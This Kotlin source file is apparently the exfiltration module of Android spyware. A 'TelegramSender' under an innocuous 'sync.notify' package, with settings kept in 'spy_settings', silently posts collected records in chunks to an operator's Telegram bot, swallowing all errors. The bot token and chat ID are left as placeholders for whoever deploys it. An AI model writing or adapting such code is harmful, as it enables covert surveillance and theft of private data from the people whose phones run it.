package com.sync.notify

import android.content.Context
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL
import java.net.URLEncoder

object TelegramSender {

 const val BOT_TOKEN = "BURAYA_TOKEN"
 const val CHAT_ID = "BURAYA_CHAT_ID"

 private const val PREF = "spy_settings"
 private const val KEY_ENABLED = "telegram_enabled"

 fun isEnabled(context: Context): Boolean {
 return context.getSharedPreferences(PREF, Context.MODE_PRIVATE)
.getBoolean(KEY_ENABLED, true)
 }

 fun setEnabled(context: Context, enabled: Boolean) {
 context.getSharedPreferences(PREF, Context.MODE_PRIVATE)
.edit().putBoolean(KEY_ENABLED, enabled).apply()
 }

 private fun post(message: String) {
 try {
 val url = URL("https://api.telegram.org/bot$BOT_TOKEN/sendMessage")
 val conn = url.openConnection() as HttpURLConnection
 conn.requestMethod = "POST"
 conn.doOutput = true
 conn.connectTimeout = 15000
 conn.readTimeout = 15000
 conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded; charset=UTF-8")

 val body = "chat_id=" + URLEncoder.encode(CHAT_ID, "UTF-8") +
 "&text=" + URLEncoder.encode(message, "UTF-8") +
 "&disable_web_page_preview=true"

 val writer = OutputStreamWriter(conn.outputStream, "UTF-8")
 writer.write(body)
 writer.flush()
 writer.close()
 conn.responseCode
 conn.disconnect()
 } catch (e: Exception) {
 }
 }

 fun send(context: Context, message: String) {
 if (!isEnabled(context)) return
 if (BOT_TOKEN.startsWith("BURAYA")) return
 Thread { post(message) }.start()
 }

 fun sendForce(context: Context, message: String) {
 if (BOT_TOKEN.startsWith("BURAYA")) return
 Thread {
 val chunks = message.chunked(3500)
 for (c in chunks) {
 post(c)
 if (chunks.size > 1) {
 try { Thread.sleep(400) } catch (e: Exception) { }
 }
 }
 }.start()
 }

 fun sendFullReport(context: Context) {
 Thread {
 val text = DataStore.exportText(context)
 if (text.isEmpty()) {
 post("Kayıt yok.")
 return@Thread
 }
 val chunks = text.chunked(3500)
 for (c in chunks) {
 post(c)
 try { Thread.sleep(500) } catch (e: Exception) { }
 }
 }.start()
 }
}
